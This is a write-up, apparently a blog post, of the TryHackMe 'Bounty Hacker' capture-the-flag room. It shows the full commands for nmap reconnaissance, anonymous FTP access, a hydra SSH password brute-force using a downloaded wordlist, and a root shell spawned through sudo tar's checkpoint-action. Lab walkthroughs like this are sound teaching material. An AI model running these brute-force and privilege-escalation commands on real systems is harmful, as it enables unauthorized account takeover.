# Bounty Hacker - TryHackMe CTF Methodology

The room says:

> You talked a big game about being the most elite hacker in the solar system. Prove it and claim your right to the status of Elite Bounty Hacker!
> 
> You were boasting on and on about your elite hacker skills in the bar and a few Bounty Hunters decided they'd take you up on claims! Prove your status is more than just a few glasses at the bar. I sense bell peppers & beef in your future!

The task is named **Living up to the title**.

Deploy the machines first.

## Reconnaissance

Running `nmap` to scan for open ports.

I used:

```bash
nmap -sV -sC -p- --open -Pn -n <target_ip>
```

The result revealed:

```text
21/tcp open  ftp 
FTP server status:
Logged in as ftp
ftp-anon: Anonymous FTP login allowed

22/tcp open  ssh
80/tcp open  http
```

This is useful recon info I can use. It tells me FTP login is allowed, regardless of credentials, and we can SSH too.

I decided to start with the IP first.

```bash
curl <target_ip>
```

It revealed the page source in the terminal:

> Jet says: Now you told Spike here you can hack any computer in the system. We'd let Ed do it but we need her working on something else and you were getting real bold in that bar back there. Now take a look around and see if you can get that root the system and don't ask any questions you know you don't need the answer to, if you're lucky I'll even make you some bell peppers and beef.

What's more worth noticing is that Ed says, "You should have access to the device they are talking about on your computer."

A direct signal to hack the way in.

## Initial Access

Since FTP allows anonymous login, I decided to try that first.

```bash
ftp <target_ip>
```

It asks for a name: `anonymous`, because our `nmap` recon earlier confirmed that anonymous login is allowed.

We are inside. `ls` to list, and we see two `.txt` files named `locks.txt` and `task.txt`.

```text
get locks.txt
get task.txt
```

We downloaded them to our computer.

```text
ftp> bye
221 Goodbye.
```

Now we read them.

```bash
cat locks.txt
```

Looks like a password list. We can use `hydra` for that.

```bash
cat task.txt
```

```text
1.) Protect Vicious.
2.) Plan for Red Eye pickup on the moon.

-REDACTED
```

I got a name. I need to sort out the password now, using `hydra` to brute-force.

Since FTP only allows anonymous access without a user account and HTTP only serves a static page, SSH on port 22 is the only service where we can log in with a valid username and password to get a shell.

```bash
hydra -l REDACTED -P locks.txt ssh://<TARGET_IP>
```

```text
[DATA] attacking ssh://<TARGET_IP>
[22][ssh] host: <TARGET_IP>   login: REDACTED   password: REDACTED
```

I have a username and a password now for SSH.

```bash
ssh REDACTED@<TARGET_IP>
```

We are inside `REDACTED` desktop!

```bash
ls
cat user.txt
```

```text
THM{REDACTED}
```

I got a flag. I want to see what else there is.

## Privilege Escalation

Time to go for privilege escalation.

```bash
sudo -l
```

```text
Matching Defaults entries for REDACTED on <target_ip>:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User REDACTED may run the following commands on <target_ip>:
    (root) /bin/tar
```

I see that `REDACTED` can run `/bin/tar` as root without a password. I use the classic `tar` checkpoint trick to spawn a root shell:

```bash
sudo /bin/tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
```

Once I have a root shell (`#` marked), I check what we have using `ls`.

I see `user.txt`.

```bash
cat /root/root.txt
```

```text
THM{REDACTED}
```

## Conclusion

With that, the objectives of the room are clear. I am Frontman369, and you just finished reading my attack methodology, where I clearly expressed my why > how > what steps. Thank you for reading this.

I completed this room twice: first for myself, and then to explain my methodology in a writeup. I kept taking notes of everything useful I did during the second time, and tried my best to REDACT anything that might be harmful for learners. However, I am human, and if I made any mistake, please forgive me.

And I learned that with repetition comes expertise, and with expertise comes mastery.
